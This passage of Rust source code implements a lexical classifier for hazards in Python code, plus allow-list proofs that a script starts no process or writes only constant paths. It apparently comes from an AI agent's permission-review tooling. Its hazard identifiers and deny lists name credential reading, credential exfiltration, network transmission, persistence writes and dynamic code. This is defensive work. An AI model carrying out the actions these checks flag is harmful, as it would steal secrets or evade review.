//! Bounded, review-oriented classification of Python source hazards.
//!
//! This is a small lexical classifier, not a Python parser or a final policy
//! decision. It ignores comments and string contents as code, recognizes a
//! limited set of call and path shapes, and reports incomplete analysis when
//! a hard resource bound prevents examining the whole input. Callers should
//! treat a hazard as a reason for review and must not treat Safe as proof that
//! arbitrary Python is harmless.

use std::collections::{HashMap, HashSet};
use std::ops::Range;

/// Maximum number of source bytes examined by analyze_python_source.
pub const MAX_SOURCE_BYTES: usize = 32 * 1024;
/// Maximum number of lexical tokens retained for analysis.
pub const MAX_TOKENS: usize = 4096;
/// Maximum nesting depth accepted while pairing delimiters.
pub const MAX_NESTING_DEPTH: usize = 32;

/// Stable identifiers returned in PythonSourceAnalysis::reasons.
pub mod reason {
    pub const FILE_WRITE: &str = "python.file_write";
    pub const FILE_DELETE: &str = "python.file_delete";
    pub const PROTECTED_SUBPROCESS_DELETE: &str = "python.protected_subprocess_delete";
    pub const CREDENTIAL_READ: &str = "python.credential_read";
    pub const CREDENTIAL_DISCLOSURE: &str = "python.credential_disclosure";
    pub const NETWORK_TRANSMIT: &str = "python.network_transmit";
    pub const PERSISTENCE_WRITE: &str = "python.persistence_write";
    pub const RESOURCE_EXHAUSTION: &str = "python.resource_exhaustion";
    pub const DATA_DERIVED_TRAVERSAL: &str = "python.data_derived_traversal";
    pub const CONSTANT_INDIRECTION: &str = "python.constant_indirection";
    pub const DYNAMIC_CODE: &str = "python.dynamic_code";
    pub const CREDENTIAL_EXFILTRATION: &str = "python.credential_exfiltration";
    /// A chmod-family call whose mode could set a set-id bit (U25-R2).
    pub const SETID_MODE: &str = "python.setid_mode";
}

/// Overall result. Incomplete takes precedence over Hazard, while any hazards
/// found in the analyzed prefix remain available in reasons.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PythonAnalysisStatus {
    Safe,
    Hazard,
    Incomplete,
}

/// The bound that stopped analysis, when one was reached.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PythonAnalysisLimit {
    SourceBytes,
    Tokens,
    NestingDepth,
    UnterminatedString,
    UnanalyzedInterpolation,
    NonAsciiSyntax,
    UnbalancedDelimiter,
    UnanalyzedStringEscape,
    UnanalyzedSubprocessCommand,
    UnanalyzedResourceExpression,
}

/// Result metadata and stable hazard identifiers.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PythonSourceAnalysis {
    pub status: PythonAnalysisStatus,
    pub reasons: Vec<&'static str>,
    pub input_bytes: usize,
    pub analyzed_bytes: usize,
    pub token_count: usize,
    pub limit: Option<PythonAnalysisLimit>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum TokenKind {
    Identifier,
    String,
    Number,
    Symbol,
    Newline,
}

#[derive(Debug, Clone)]
struct Token {
    kind: TokenKind,
    text: String,
}

#[derive(Debug)]
struct Tokenized {
    tokens: Vec<Token>,
    analyzed_bytes: usize,
    limit: Option<PythonAnalysisLimit>,
    /// Round 3, A (review #15567): a limit that leaves the tokens incomplete
    /// or wrong (source bytes, token count, an unterminated string, non-ASCII
    /// syntax), whichever limit came first; a string-content limit (an
    /// f-string's `{}`, a `\N{…}` escape) leaves them whole.
    broken: bool,
}

#[derive(Debug)]
struct CallSite {
    name: String,
    open: usize,
    close: usize,
    args: Vec<Range<usize>>,
    indirect: bool,
    /// The same call named by the bare from-imported name (`unlink` for
    /// `from os import unlink`), as the analysis named it before from-imports
    /// were bound to their module. Kept beside the module-qualified site so
    /// the binding fix only adds reasons (review #13543): a bare name some
    /// checks match (`open`, `exec`, `dotenv_values`, `fork`) still matches
    /// for `from codecs import open`. R2's set-id check decides on the
    /// qualified site only.
    from_import_fallback: bool,
}

#[derive(Debug)]
enum NoProcessImport {
    Module(String),
    Callable(String),
    Data,
}

/// Prove only the absence of process execution and mode changes in a small
/// Python subset. File reads/writes still require the ordinary source review.
///
/// Unlike the hazard classifier, this is a closed capability check: imports
/// must precede executable statements, module exports and methods are explicit,
/// and callable values cannot escape into aliases or indirect calls. Every
/// helper body is inspected regardless of whether a call to it is visible.
pub(crate) fn python_runs_no_process(source: &str) -> bool {
    if source.len() > MAX_SOURCE_BYTES {
        return false;
    }
    // Python's source decoder and universal newlines must not reinterpret text
    // that the lexer regarded as a comment or a string.
    if source.contains('\r')
        || source
            .lines()
            .take(2)
            .any(|line| line.trim_start().starts_with('#') && line.contains("coding"))
    {
        return false;
    }
    let tokenized = tokenize(source);
    if tokenized.limit.is_some() || tokenized.analyzed_bytes != source.len() {
        return false;
    }
    if pair_delimiters(&tokenized.tokens).limit.is_some() {
        return false;
    }
    // Python joins physical lines inside delimiters. Preserve statement
    // boundaries elsewhere, but do not let a newline hide an attribute
    // receiver, callable or interpolation prefix from the checks below.
    let mut depth = 0;
    let tokens: Vec<_> = tokenized
        .tokens
        .into_iter()
        .filter(|token| {
            if token.kind == TokenKind::Symbol {
                match token.text.as_str() {
                    "(" | "[" | "{" => depth += 1,
                    ")" | "]" | "}" => depth -= 1,
                    _ => {}
                }
            }
            token.kind != TokenKind::Newline || depth == 0
        })
        .collect();
    let tokens = &tokens;
    let paired = pair_delimiters(tokens);
    if tokens.iter().enumerate().any(|(index, token)| {
        token.kind == TokenKind::Identifier
            && !is_sys_exit_member(tokens, index)
            && (token.text.contains("__")
                || matches!(
                    token.text.as_str(),
                    "eval"
                        | "exec"
                        | "execfile"
                        | "reload"
                        | "compile"
                        | "breakpoint"
                        | "globals"
                        | "locals"
                        | "vars"
                        | "getattr"
                        | "setattr"
                        | "delattr"
                        | "help"
                        | "input"
                        | "type"
                        | "object"
                        | "super"
                        | "property"
                        | "classmethod"
                        | "staticmethod"
                        | "dir"
                        | "exit"
                        | "quit"
                        | "license"
                        | "credits"
                        | "copyright"
                        | "opener"
                        | "os"
                        | "chmod"
                        | "lchmod"
                        | "fchmod"
                        | "copymode"
                        | "copystat"
                        | "symlink_to"
                        | "hardlink_to"
                        | "class"
                        | "lambda"
                        | "async"
                        | "await"
                        | "yield"
                        | "nonlocal"
                        | "del"
                        | "for"
                        | "try"
                        | "except"
                        | "finally"
                        | "raise"
                        | "match"
                        | "case"
                ))
    }) {
        return false;
    }
    let Some((imports, prefix_end)) = no_process_import_preamble(tokens) else {
        return false;
    };
    let mut locals = HashSet::new();
    let mut helpers = HashSet::new();
    let mut headers = HashSet::new();
    for at in prefix_end..tokens.len() {
        if tokens[at].kind != TokenKind::Identifier {
            continue;
        }
        if token_is(tokens, at, "def") {
            let Some(name) = tokens
                .get(at + 1)
                .filter(|t| t.kind == TokenKind::Identifier)
            else {
                return false;
            };
            if imports.contains_key(&name.text)
                || no_process_builtin(&name.text)
                || !token_is(tokens, at + 2, "(")
            {
                return false;
            }
            let Some(close) = paired.pairs[at + 2] else {
                return false;
            };
            if !token_is(tokens, close + 1, ":") {
                return false;
            }
            // Simple named parameters only: no annotations, decorators,
            // defaults, variadics or implicit callable construction.
            let mut want_name = true;
            for token in &tokens[at + 3..close] {
                if want_name && token.kind == TokenKind::Identifier {
                    if imports.contains_key(&token.text) || no_process_builtin(&token.text) {
                        return false;
                    }
                    locals.insert(token.text.as_str());
                } else if want_name || token.text != "," {
                    return false;
                }
                want_name = !want_name;
            }
            helpers.insert(name.text.as_str());
            headers.extend(at..=close + 1);
        } else if token_is(tokens, at + 1, "=") || at > prefix_end && token_is(tokens, at - 1, "as")
        {
            if imports.contains_key(&tokens[at].text) || no_process_builtin(&tokens[at].text) {
                return false;
            }
            locals.insert(tokens[at].text.as_str());
        }
    }

    for at in prefix_end..tokens.len() {
        if headers.contains(&at) {
            continue;
        }
        let token = &tokens[at];
        let previous = at.checked_sub(1).and_then(|at| tokens.get(at));
        match token.kind {
            TokenKind::Identifier => {
                if matches!(token.text.as_str(), "import" | "from") {
                    return false;
                }
                if token_is(tokens, at + 1, "(") {
                    let call_name = match imports.get(&token.text) {
                        Some(NoProcessImport::Callable(name))
                            if previous.is_none_or(|token| token.text != ".") =>
                        {
                            name.as_str()
                        }
                        _ => token.text.as_str(),
                    };
                    if !no_process_call_arguments(call_name, at + 1, tokens, &paired.pairs) {
                        return false;
                    }
                }
                if previous.is_some_and(|token| token.text == ".") {
                    if let Some(NoProcessImport::Module(module)) = at
                        .checked_sub(2)
                        .and_then(|root| imports.get(&tokens[root].text))
                    {
                        match no_process_module_member(module, &token.text) {
                            Some(NoProcessImport::Callable(_)) if token_is(tokens, at + 1, "(") => {
                            }
                            Some(NoProcessImport::Data) if !token_is(tokens, at + 1, "(") => {}
                            _ => return false,
                        }
                    } else if !no_process_method(&token.text) || !token_is(tokens, at + 1, "(") {
                        return false;
                    }
                } else if let Some(import) = imports.get(&token.text) {
                    match import {
                        NoProcessImport::Module(_) if token_is(tokens, at + 1, ".") => {}
                        NoProcessImport::Callable(_) if token_is(tokens, at + 1, "(") => {}
                        NoProcessImport::Data if !token_is(tokens, at + 1, "(") => {}
                        _ => return false,
                    }
                } else if no_process_builtin(&token.text) || helpers.contains(token.text.as_str()) {
                    if !token_is(tokens, at + 1, "(") {
                        return false;
                    }
                } else if tokens
                    .get(at + 1)
                    .is_some_and(|t| t.kind == TokenKind::String)
                {
                    // The lexer recognizes f-string interpolation, but not
                    // Python 3.14 t-strings or future interpolation prefixes.
                    if !matches!(
                        token.text.to_ascii_lowercase().as_str(),
                        "r" | "b"
                            | "u"
                            | "f"
                            | "br"
                            | "rb"
                            | "fr"
                            | "rf"
                            | "return"
                            | "assert"
                            | "in"
                            | "is"
                            | "not"
                    ) {
                        return false;
                    }
                } else if !matches!(
                    token.text.as_str(),
                    "True"
                        | "False"
                        | "None"
                        | "and"
                        | "or"
                        | "not"
                        | "in"
                        | "is"
                        | "if"
                        | "elif"
                        | "else"
                        | "while"
                        | "break"
                        | "continue"
                        | "pass"
                        | "return"
                        | "assert"
                        | "global"
                        | "with"
                        | "as"
                ) && (!locals.contains(token.text.as_str())
                    || token_is(tokens, at + 1, "("))
                {
                    return false;
                }
            }
            TokenKind::Symbol => match token.text.as_str() {
                "(" => {
                    if previous.is_some_and(|token| {
                        matches!(token.kind, TokenKind::String | TokenKind::Number)
                            || matches!(token.text.as_str(), ")" | "]" | "}")
                    }) {
                        return false;
                    }
                }
                "=" | "+=" | "-=" => {
                    // Only a plain local/keyword binding; no mutation of a
                    // module, attribute or container obtained from a module.
                    if !previous.is_some_and(|token| token.kind == TokenKind::Identifier)
                        || at >= 2 && token_is(tokens, at - 2, ".")
                    {
                        return false;
                    }
                }
                "." | ")" | "[" | "]" | "{" | "}" | ":" | "," | ";" | "+" | "-" | "*" | "**"
                | "/" | "//" | "%" | "==" | "!=" | "<" | ">" | "<=" | ">=" | "&" | "|" | "^"
                | "~" => {}
                _ => return false,
            },
            TokenKind::Number => {
                // The shared lexer folds dots/letters into Number tokens.
                // Admit only plain decimal integers/floats here, so attribute
                // access such as 0..__class__ cannot disappear into a number.
                let parts: Vec<_> = token.text.split('.').collect();
                if parts.len() > 2
                    || parts.iter().any(|part| {
                        !part
                            .bytes()
                            .all(|byte| byte.is_ascii_digit() || byte == b'_')
                    })
                    || token.text.bytes().enumerate().any(|(index, byte)| {
                        byte == b'_'
                            && (index == 0
                                || !token.text.as_bytes()[index - 1].is_ascii_digit()
                                || !token
                                    .text
                                    .as_bytes()
                                    .get(index + 1)
                                    .is_some_and(u8::is_ascii_digit))
                    })
                {
                    return false;
                }
            }
            TokenKind::String | TokenKind::Newline => {}
        }
    }
    true
}

fn no_process_call_arguments(
    name: &str,
    open: usize,
    tokens: &[Token],
    pairs: &[Option<usize>],
) -> bool {
    let Some(close) = pairs[open] else {
        return false;
    };
    // The review classifier's split_args deliberately works on token text.
    // A proof must distinguish a comma symbol from a comma string literal.
    let mut arguments = Vec::new();
    let mut start = open + 1;
    let mut cursor = start;
    while cursor < close {
        if let Some(end) = pairs[cursor].filter(|end| *end > cursor) {
            cursor = end + 1;
        } else if tokens[cursor].kind == TokenKind::Symbol && token_is(tokens, cursor, ",") {
            if start < cursor {
                arguments.push(start..cursor);
            }
            cursor += 1;
            start = cursor;
        } else {
            cursor += 1;
        }
    }
    if start < close {
        arguments.push(start..close);
    }
    let mut positional = 0;
    for argument in arguments {
        if matches!(tokens[argument.start].text.as_str(), "*" | "**") {
            return false;
        }
        if argument.len() >= 2
            && tokens[argument.start].kind == TokenKind::Identifier
            && tokens[argument.start + 1].kind == TokenKind::Symbol
            && token_is(tokens, argument.start + 1, "=")
        {
            if token_is(tokens, argument.start, "encoding")
                && !(argument.len() == 3
                    && (tokens[argument.start + 2].kind == TokenKind::String
                        && matches!(
                            tokens[argument.start + 2].text.as_str(),
                            "utf-8" | "utf8" | "utf_8" | "ascii"
                        )
                        || tokens[argument.start + 2].kind == TokenKind::Identifier
                            && token_is(tokens, argument.start + 2, "None")))
            {
                return false;
            }
        } else {
            positional += 1;
        }
    }
    // Arbitrary codec lookup may import executable Python after a file write.
    // Keep encoding arguments named and literal; exclude positional routes.
    match name {
        "open" => positional <= 2,
        "read_text" => positional == 0,
        "write_text" | "str" | "bytes" | "bytearray" => positional <= 1,
        _ => true,
    }
}

fn no_process_import_preamble(
    tokens: &[Token],
) -> Option<(HashMap<String, NoProcessImport>, usize)> {
    const MODULES: &[&str] = &[
        "sys",
        "json",
        "re",
        "collections",
        "hashlib",
        "textwrap",
        "difflib",
        "itertools",
        "functools",
        "string",
        "math",
        "datetime",
        "time",
        "typing",
        "dataclasses",
        "enum",
        "csv",
        "io",
        "base64",
        "struct",
        "copy",
        "pprint",
        "unicodedata",
        "pathlib",
    ];
    let mut imports = HashMap::new();
    let mut at = 0;
    loop {
        while tokens
            .get(at)
            .is_some_and(|token| token.kind == TokenKind::Newline || token.text == ";")
        {
            at += 1;
        }
        if !tokens.get(at).is_some_and(|token| {
            token.kind == TokenKind::Identifier && matches!(token.text.as_str(), "import" | "from")
        }) {
            return Some((imports, at));
        }
        let from = token_is(tokens, at, "from");
        at += 1;
        let module = if from {
            let module = tokens.get(at)?;
            if module.kind != TokenKind::Identifier
                || !MODULES.contains(&module.text.as_str())
                || !token_is(tokens, at + 1, "import")
            {
                return None;
            }
            at += 2;
            Some(module.text.as_str())
        } else {
            None
        };
        loop {
            let name = tokens.get(at)?;
            if name.kind != TokenKind::Identifier {
                return None;
            }
            let imported = if let Some(module) = module {
                no_process_module_member(module, &name.text)?
            } else if MODULES.contains(&name.text.as_str()) {
                NoProcessImport::Module(name.text.clone())
            } else {
                return None;
            };
            at += 1;
            let alias = if token_is(tokens, at, "as") {
                at += 1;
                let alias = tokens.get(at)?;
                if alias.kind != TokenKind::Identifier {
                    return None;
                }
                at += 1;
                &alias.text
            } else {
                &name.text
            };
            if imports.insert(alias.clone(), imported).is_some() {
                return None;
            }
            if token_is(tokens, at, ",") {
                at += 1;
            } else if tokens
                .get(at)
                .is_none_or(|token| token.kind == TokenKind::Newline || token.text == ";")
            {
                break;
            } else {
                return None;
            }
        }
    }
}

fn no_process_builtin(name: &str) -> bool {
    matches!(
        name,
        "open"
            | "print"
            | "len"
            | "str"
            | "int"
            | "float"
            | "bool"
            | "list"
            | "dict"
            | "tuple"
            | "set"
            | "frozenset"
            | "bytes"
            | "bytearray"
            | "range"
            | "enumerate"
            | "zip"
            | "sorted"
            | "reversed"
            | "sum"
            | "min"
            | "max"
            | "abs"
            | "all"
            | "any"
            | "round"
            | "ord"
            | "chr"
            | "repr"
            | "ascii"
            | "bin"
            | "hex"
            | "oct"
    )
}

fn no_process_method(name: &str) -> bool {
    matches!(
        name,
        "read"
            | "readline"
            | "readlines"
            | "write"
            | "writelines"
            | "close"
            | "flush"
            | "seek"
            | "tell"
            | "read_text"
            | "write_text"
            | "read_bytes"
            | "write_bytes"
            | "open"
            | "replace"
            | "count"
            | "index"
            | "find"
            | "rfind"
            | "rindex"
            | "startswith"
            | "endswith"
            | "strip"
            | "lstrip"
            | "rstrip"
            | "split"
            | "rsplit"
            | "splitlines"
            | "join"
            | "partition"
            | "rpartition"
            | "lower"
            | "upper"
            | "casefold"
            | "capitalize"
            | "title"
            | "swapcase"
            | "format"
            | "format_map"
            | "removeprefix"
            | "removesuffix"
            | "append"
            | "extend"
            | "insert"
            | "pop"
            | "remove"
            | "clear"
            | "reverse"
            | "sort"
            | "copy"
            | "get"
            | "keys"
            | "values"
            | "items"
            | "setdefault"
            | "update"
            | "add"
            | "discard"
            | "union"
            | "intersection"
            | "difference"
            | "group"
            | "groups"
            | "groupdict"
            | "start"
            | "end"
            | "span"
            | "digest"
            | "hexdigest"
            | "getvalue"
            | "writerow"
            | "writerows"
            | "isoformat"
    )
}

fn no_process_module_member(module: &str, member: &str) -> Option<NoProcessImport> {
    let (calls, data): (&[&str], &[&str]) = match module {
        // `sys.exit` raises `SystemExit`: it ends this interpreter and starts
        // nothing (U25, rule Deny `b4d82a4f`: a findings-file edit that exits
        // on an anchor mismatch).
        // Keep this list small: `importlib.util.find_spec` is proved a read
        // only because a body cannot reach what the lookup consults
        // (`sys.meta_path`, `sys.modules`, `sys.path_hooks`, `sys.path`;
        // review #17361, review 01 of 572e3f74). Adding one of those here
        // fails `the_read_proof_reads_a_literal_top_level_find_spec`.
        "sys" => (
            &["exit"],
            &["argv", "stdin", "stdout", "stderr", "version", "platform"],
        ),
        "pathlib" => (
            &["Path", "PurePath", "PurePosixPath", "PureWindowsPath"],
            &[],
        ),
        "json" => (&["loads", "dumps", "load", "dump"], &[]),
        "re" => (
            &[
                "sub",
                "subn",
                "search",
                "match",
                "fullmatch",
                "findall",
                "finditer",
                "split",
                "escape",
            ],
            &["IGNORECASE", "MULTILINE", "DOTALL", "ASCII", "VERBOSE"],
        ),
        "collections" => (&["Counter", "defaultdict", "deque", "OrderedDict"], &[]),
        "hashlib" => (
            &[
                "md5", "sha1", "sha224", "sha256", "sha384", "sha512", "blake2b", "blake2s",
            ],
            &[],
        ),
        "textwrap" => (&["dedent", "indent", "fill", "wrap", "shorten"], &[]),
        "difflib" => (
            &["unified_diff", "context_diff", "ndiff", "get_close_matches"],
            &[],
        ),
        "itertools" => (
            &[
                "chain",
                "combinations",
                "permutations",
                "product",
                "repeat",
                "cycle",
                "islice",
                "count",
                "zip_longest",
            ],
            &[],
        ),
        "string" => (
            &[],
            &[
                "ascii_letters",
                "ascii_lowercase",
                "ascii_uppercase",
                "digits",
                "hexdigits",
                "octdigits",
                "punctuation",
                "printable",
                "whitespace",
            ],
        ),
        "math" => (
            &[
                "ceil", "floor", "sqrt", "isfinite", "isinf", "isnan", "fabs", "log", "log2",
                "log10", "exp", "sin", "cos", "tan",
            ],
            &["pi", "e", "tau", "inf", "nan"],
        ),
        "datetime" => (&["date", "datetime", "timedelta"], &[]),
        "time" => (&["time", "monotonic", "perf_counter", "sleep"], &[]),
        "csv" => (
            &["reader", "writer", "DictReader", "DictWriter"],
            &[
                "QUOTE_ALL",
                "QUOTE_MINIMAL",
                "QUOTE_NONE",
                "QUOTE_NONNUMERIC",
            ],
        ),
        "io" => (&["open", "StringIO", "BytesIO"], &[]),
        "base64" => (
            &[
                "b64encode",
                "b64decode",
                "urlsafe_b64encode",
                "urlsafe_b64decode",
                "b16encode",
                "b16decode",
                "b32encode",
                "b32decode",
            ],
            &[],
        ),
        "struct" => (&["pack", "unpack", "calcsize", "iter_unpack"], &[]),
        "copy" => (&["copy", "deepcopy"], &[]),
        "pprint" => (&["pformat", "pprint", "pp"], &[]),
        "unicodedata" => (
            &[
                "normalize",
                "lookup",
                "name",
                "category",
                "combining",
                "decimal",
                "digit",
                "numeric",
                "is_normalized",
            ],
            &["unidata_version"],
        ),
        // Importing these modules is supported, but their reflective or
        // code-generating APIs are deliberately outside the proof subset.
        "functools" | "typing" | "dataclasses" | "enum" => (&[], &[]),
        _ => return None,
    };
    if calls.contains(&member) {
        Some(NoProcessImport::Callable(member.to_owned()))
    } else if data.contains(&member) {
        Some(NoProcessImport::Data)
    } else {
        None
    }
}

/// U25 (rule Deny `b4d82a4f`): `exit` as the member in a literal `sys.exit`
/// (not `x.sys.exit`). The bare `exit`/`quit` builtins stay banned: they are
/// `site` objects, like `help`, whose pager can start a process. The member
/// itself is still classified against `sys`'s own list below, so an alias of
/// another module named `sys` does not pass.
fn is_sys_exit_member(tokens: &[Token], index: usize) -> bool {
    let at = |offset: usize| index.checked_sub(offset).and_then(|at| tokens.get(at));
    tokens[index].text == "exit"
        && at(1).is_some_and(|dot| dot.kind == TokenKind::Symbol && dot.text == ".")
        && at(2).is_some_and(|module| module.kind == TokenKind::Identifier && module.text == "sys")
        && !at(3).is_some_and(|before| before.kind == TokenKind::Symbol && before.text == ".")
}

/// U26 (review #16052, review #16054 and #16061): the files a Python body
/// writes, when nothing else in it can change a file or start a process.
/// This is `agent_plugin_switch_off`'s read-only proof. `None` means some
/// part of the body is outside the proof, and the caller keeps its own
/// fallback.
///
/// A closed allow-list over the tokens, like [`python_runs_no_process`]:
/// - imports come first, from the modules [`read_only_module_member`] lists,
///   under any alias;
/// - every call is a listed builtin, module member, class method or method;
///   a builtin, a module member or a class is never a value, and a member
///   that is not called must be listed data ([`READ_ONLY_DATA`]), so no
///   method can be kept and called later;
/// - `open(…)` and `.open(…)` take no mode or a literal read mode;
///   `.replace(…)` takes two or more positional arguments (with one it is
///   `Path.replace`, a rename) and `.copy()` none (with one it is Python
///   3.14's `Path.copy`);
/// - a file is written only by `.write_text(…)` or `.write_bytes(…)` on a
///   receiver that folds to a constant path ([`ReadOnlyProof::constant_path`]),
///   and that path is returned; `Path.home()` folds to `~`;
/// - `subprocess` runs only a constant argv that [`read_only_argv`] accepts.
pub(crate) fn python_proved_write_targets(source: &str) -> Option<Vec<String>> {
    if source.len() > MAX_SOURCE_BYTES {
        return None;
    }
    // As in `python_runs_no_process`: Python's source decoder and universal
    // newlines must not reinterpret text the lexer read as a comment or a
    // string.
    if source.contains('\r')
        || source
            .lines()
            .take(2)
            .any(|line| line.trim_start().starts_with('#') && line.contains("coding"))
    {
        return None;
    }
    let tokenized = tokenize_with(source, true);
    if tokenized.limit.is_some() || tokenized.analyzed_bytes != source.len() {
        return None;
    }
    // Python joins physical lines inside delimiters, so a newline there
    // neither ends a statement nor hides a receiver.
    let mut depth = 0i32;
    let tokens: Vec<Token> = tokenized
        .tokens
        .into_iter()
        .filter(|token| {
            if token.kind == TokenKind::Symbol {
                match token.text.as_str() {
                    "(" | "[" | "{" => depth += 1,
                    ")" | "]" | "}" => depth -= 1,
                    _ => {}
                }
            }
            token.kind != TokenKind::Newline || depth == 0
        })
        .collect();
    let tokens = &tokens;
    let paired = pair_delimiters(tokens);
    if paired.limit.is_some() {
        return None;
    }
    let (imports, prefix_end) = read_only_import_preamble(tokens)?;
    if !read_only_statements(tokens, prefix_end) {
        return None;
    }
    let bound = read_only_bindings(tokens, prefix_end, &imports)?;
    let mut proof = ReadOnlyProof {
        tokens,
        pairs: &paired.pairs,
        imports: &imports,
        constants: HashMap::new(),
    };
    proof.bind_constants(prefix_end, &bound);
    let mut targets = Vec::new();
    for at in prefix_end..tokens.len() {
        let token = &tokens[at];
        let previous = at.checked_sub(1).map(|at| &tokens[at]);
        let called = symbol_is(tokens, at + 1, "(");
        match token.kind {
            TokenKind::Identifier => {
                let text = token.text.as_str();
                let import = imports.get(text);
                let member = previous.is_some_and(|previous| {
                    previous.kind == TokenKind::Symbol && previous.text == "."
                });
                let call_name = match import {
                    Some(ReadOnlyImport::Callable(_, name)) if !member => name.as_str(),
                    _ => text,
                };
                if called && !proof.call_arguments_ok(call_name, at + 1) {
                    return None;
                }
                if member {
                    match proof.member_root(at.checked_sub(2)?) {
                        MemberRoot::Module(module) => match read_only_module_member(module, text) {
                            Some(ReadOnlyMember::Call) if called => {
                                if module == "subprocess" && !proof.read_only_subprocess(at + 1) {
                                    return None;
                                }
                            }
                            // A class of the module; its class method is
                            // the next member.
                            Some(ReadOnlyMember::Call | ReadOnlyMember::Namespace)
                                if symbol_is(tokens, at + 1, ".") => {}
                            Some(ReadOnlyMember::Data) if !called => {}
                            _ => return None,
                        },
                        MemberRoot::Class(module, class) => {
                            if !called || !read_only_class_method(module, class, text) {
                                return None;
                            }
                            if (module, class) == ("importlib", "util")
                                && !proof.literal_top_level_module(at + 1)
                            {
                                return None;
                            }
                        }
                        MemberRoot::Value if !called => {
                            if !READ_ONLY_DATA.contains(&text) {
                                return None;
                            }
                        }
                        MemberRoot::Value => match text {
                            "write_text" | "write_bytes" => {
                                let start = proof.primary_start(at - 1)?;
                                targets.push(proof.constant_path(start..at - 1)?);
                            }
                            "open" => {
                                if !proof.read_mode_only(at + 1, 0) {
                                    return None;
                                }
                            }
                            "replace" => {
                                if proof.positional_count(at + 1)? < 2 {
                                    return None;
                                }
                            }
                            "copy" => {
                                if paired.pairs[at + 1] != Some(at + 2) {
                                    return None;
                                }
                            }
                            _ if READ_ONLY_METHODS.contains(&text) => {}
                            _ => return None,
                        },
                    }
                } else if let Some(import) = import {
                    match import {
                        ReadOnlyImport::Module(_) if symbol_is(tokens, at + 1, ".") => {}
                        ReadOnlyImport::Callable(module, _) if called => {
                            if module == "subprocess" && !proof.read_only_subprocess(at + 1) {
                                return None;
                            }
                        }
                        // A class or a namespace; its class method is the
                        // next member.
                        ReadOnlyImport::Callable(..) | ReadOnlyImport::Namespace(..)
                            if symbol_is(tokens, at + 1, ".") => {}
                        ReadOnlyImport::Data if !called => {}
                        _ => return None,
                    }
                } else if READ_ONLY_BUILTINS.contains(&text) {
                    if !called || (text == "open" && !proof.read_mode_only(at + 1, 1)) {
                        return None;
                    }
                } else if READ_ONLY_KEYWORDS.contains(&text) {
                } else if tokens
                    .get(at + 1)
                    .is_some_and(|next| next.kind == TokenKind::String)
                {
                    // A string prefix; an f-string with `{}` already stopped
                    // the proof at the tokenizer's limit.
                    if !matches!(
                        text.to_ascii_lowercase().as_str(),
                        "r" | "b" | "u" | "f" | "br" | "rb" | "fr" | "rf"
                    ) {
                        return None;
                    }
                } else if called || !bound.contains_key(text) {
                    // Only a name the body binds is a value, and no such
                    // name is ever called.
                    return None;
                }
            }
            TokenKind::Symbol => match token.text.as_str() {
                "(" => {
                    // No call of a literal, a call's result or a subscript.
                    if previous.is_some_and(|previous| {
                        matches!(previous.kind, TokenKind::String | TokenKind::Number)
                            || (previous.kind == TokenKind::Symbol
                                && matches!(previous.text.as_str(), ")" | "]" | "}"))
                    }) {
                        return None;
                    }
                }
                "=" | "+=" | "-=" => {
                    // A plain name or a keyword argument only: no attribute,
                    // subscript or augmented operator other than these.
                    if !previous.is_some_and(|previous| previous.kind == TokenKind::Identifier)
                        || (at >= 2 && symbol_is(tokens, at - 2, "."))
                    {
                        return None;
                    }
                }
                "." | ")" | "[" | "]" | "{" | "}" | ":" | "," | ";" | "+" | "-" | "*" | "**"
                | "/" | "//" | "%" | "==" | "!=" | "<" | ">" | "<=" | ">=" | "&" | "|" | "^"
                | "~" => {}
                _ => return None,
            },
            TokenKind::Number => {
                // As in `python_runs_no_process`: plain decimal numbers only,
                // so an attribute cannot hide in a number token.
                let parts: Vec<_> = token.text.split('.').collect();
                if parts.len() > 2
                    || parts.iter().any(|part| {
                        !part
                            .bytes()
                            .all(|byte| byte.is_ascii_digit() || byte == b'_')
                    })
                    || token.text.bytes().enumerate().any(|(index, byte)| {
                        byte == b'_'
                            && (index == 0
                                || !token.text.as_bytes()[index - 1].is_ascii_digit()
                                || !token
                                    .text
                                    .as_bytes()
                                    .get(index + 1)
                                    .is_some_and(u8::is_ascii_digit))
                    })
                {
                    return None;
                }
            }
            TokenKind::String | TokenKind::Newline => {}
        }
    }
    Some(targets)
}

/// The builtins a read-only body may call. None of them is ever a value, so
/// `map(open, …)` is outside the proof (review #16061). `open` takes a read
/// mode ([`ReadOnlyProof::read_mode_only`]).
const READ_ONLY_BUILTINS: &[&str] = &[
    "print",
    "len",
    "str",
    "int",
    "float",
    "bool",
    "list",
    "dict",
    "tuple",
    "set",
    "frozenset",
    "range",
    "enumerate",
    "zip",
    "sorted",
    "reversed",
    "sum",
    "min",
    "max",
    "abs",
    "all",
    "any",
    "round",
    "repr",
    "open",
];

/// The words a read-only body may use as syntax. `for` binds its targets
/// ([`read_only_bindings`]).
const READ_ONLY_KEYWORDS: &[&str] = &[
    "True", "False", "None", "and", "or", "not", "in", "is", "if", "elif", "else", "while", "for",
    "break", "continue", "pass", "assert", "with", "as",
];

/// The methods a read-only body may call on a value. None writes, creates,
/// removes, renames or copies a file: the `Path` writers (`.touch`, `.mkdir`,
/// `.unlink`, `.rmdir`, `.rename`, `.chmod`, `.symlink_to`, `.hardlink_to`
/// and 3.14's `.copy_into`, `.move`, `.move_into`) are not here, `.copy()`
/// and `.replace(…)` are checked by their arguments, and the two writers
/// return their target.
const READ_ONLY_METHODS: &[&str] = &[
    "read",
    "readline",
    "readlines",
    "close",
    "read_text",
    "read_bytes",
    "exists",
    "is_file",
    "is_dir",
    "is_symlink",
    "stat",
    "lstat",
    "iterdir",
    "glob",
    "rglob",
    "resolve",
    "absolute",
    "relative_to",
    "with_suffix",
    "with_name",
    "joinpath",
    "as_posix",
    "count",
    "index",
    "find",
    "startswith",
    "endswith",
    "strip",
    "lstrip",
    "rstrip",
    "split",
    "rsplit",
    "splitlines",
    "join",
    "partition",
    "lower",
    "upper",
    "format",
    "removeprefix",
    "removesuffix",
    "append",
    "extend",
    "insert",
    "pop",
    "get",
    "keys",
    "values",
    "items",
    "setdefault",
    "update",
    "add",
    "group",
    "groups",
    // Round 3 (a), review #16932: a match's offsets. Listed by name, as every
    // entry here is: no value this proof can reach has a `start`, `end` or
    // `span` that acts (a thread's or a process's `start` would), so a module
    // whose values do must never join READ_ONLY_MODULES without a receiver
    // check for these three (Sonnet review 01 of 2238136f, F5).
    "start",
    "end",
    "span",
    "digest",
